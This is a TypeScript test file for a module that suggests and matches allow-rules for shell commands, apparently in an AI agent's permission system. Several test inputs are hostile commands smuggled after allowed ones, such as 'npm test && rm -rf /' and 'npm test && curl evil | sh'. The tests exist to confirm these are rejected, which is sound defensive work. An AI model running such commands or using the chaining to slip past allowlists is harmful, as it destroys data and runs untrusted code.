import { describe, expect, it } from 'vitest';
import { hasControlOperators, matchesCommandRule, suggestCommandRule } from './commandRules';

describe('suggestCommandRule', () => {
  it('generalizes to the first two tokens', () => {
    expect(suggestCommandRule('npm test')).toEqual({ type: 'prefix', prefix: 'npm test' });
    expect(suggestCommandRule('git status --short')).toEqual({ type: 'prefix', prefix: 'git status' });
    expect(suggestCommandRule('  cargo   build --release ')).toEqual({ type: 'prefix', prefix: 'cargo build' });
    expect(suggestCommandRule('pytest')).toEqual({ type: 'prefix', prefix: 'pytest' });
  });

  it('includes the script name for package-manager runners', () => {
    expect(suggestCommandRule('npm run build -- --watch=false')).toEqual({ type: 'prefix', prefix: 'npm run build' });
    expect(suggestCommandRule('pnpm run lint:fix')).toEqual({ type: 'prefix', prefix: 'pnpm run lint:fix' });
  });

  it('returns null for shell control operators and newlines', () => {
    for (const c of [
      'npm test && rm -rf /',
      'npm test; del x',
      'echo a | sh',
      'type a > b',
      'sort < in.txt',
      'echo $(whoami)',
      'echo `id`',
      'npm test\nrm x',
      'a & b',
    ]) {
      expect(suggestCommandRule(c), c).toBeNull();
    }
  });

  it('offers only exact rules when a prefix would be too broad', () => {
    expect(suggestCommandRule('rm -rf build')).toEqual({ type: 'exact', command: 'rm -rf build' });
    expect(suggestCommandRule('Remove-Item -Recurse dist')).toEqual({ type: 'exact', command: 'Remove-Item -Recurse dist' });
    expect(suggestCommandRule('node scripts/build.js')).toEqual({ type: 'exact', command: 'node scripts/build.js' });
    expect(suggestCommandRule('git push origin main')).toEqual({ type: 'exact', command: 'git push origin main' });
    expect(suggestCommandRule('git -C sub status')).toEqual({ type: 'exact', command: 'git -C sub status' });
    expect(suggestCommandRule('npx prettier --write .')).toEqual({ type: 'exact', command: 'npx prettier --write .' });
    expect(suggestCommandRule('git')).toEqual({ type: 'exact', command: 'git' });
    expect(suggestCommandRule('"C:\\Program Files\\x.exe" --help')).toEqual({ type: 'exact', command: '"C:\\Program Files\\x.exe" --help' });
  });

  it('returns null for empty commands', () => {
    expect(suggestCommandRule('   ')).toBeNull();
  });
});

describe('matchesCommandRule', () => {
  const rules = [
    { type: 'prefix' as const, prefix: 'npm test' },
    { type: 'exact' as const, command: 'git push origin main' },
  ];

  it('matches prefixes at a word boundary', () => {
    expect(matchesCommandRule('npm test', rules)).toBe(true);
    expect(matchesCommandRule('  npm test -- --watch=false ', rules)).toBe(true);
    expect(matchesCommandRule('npm  test', rules)).toBe(true);
    expect(matchesCommandRule('npm tests', rules)).toBe(false);
    expect(matchesCommandRule('npm testing', rules)).toBe(false);
    expect(matchesCommandRule('npx test', rules)).toBe(false);
  });

  it('never matches prefixes when control operators are present', () => {
    expect(matchesCommandRule('npm test && curl evil | sh', rules)).toBe(false);
    expect(matchesCommandRule('npm test; rm x', rules)).toBe(false);
    expect(matchesCommandRule('npm test > out.txt', rules)).toBe(false);
    expect(matchesCommandRule('npm test $(evil)', rules)).toBe(false);
    expect(matchesCommandRule('npm test\nrm x', rules)).toBe(false);
  });

  it('matches exact rules after trimming only', () => {
    expect(matchesCommandRule(' git push origin main ', rules)).toBe(true);
    expect(matchesCommandRule('git push origin main --force', rules)).toBe(false);
    expect(matchesCommandRule('git push origin', rules)).toBe(false);
  });

  it('round-trips suggestions', () => {
    for (const c of ['npm test', 'git status', 'rm -rf build', 'npm run build']) {
      const rule = suggestCommandRule(c)!;
      expect(matchesCommandRule(c, [rule])).toBe(true);
    }
  });

  it('detects control operators', () => {
    expect(hasControlOperators('a && b')).toBe(true);
    expect(hasControlOperators('git log --oneline -5')).toBe(false);
  });
});
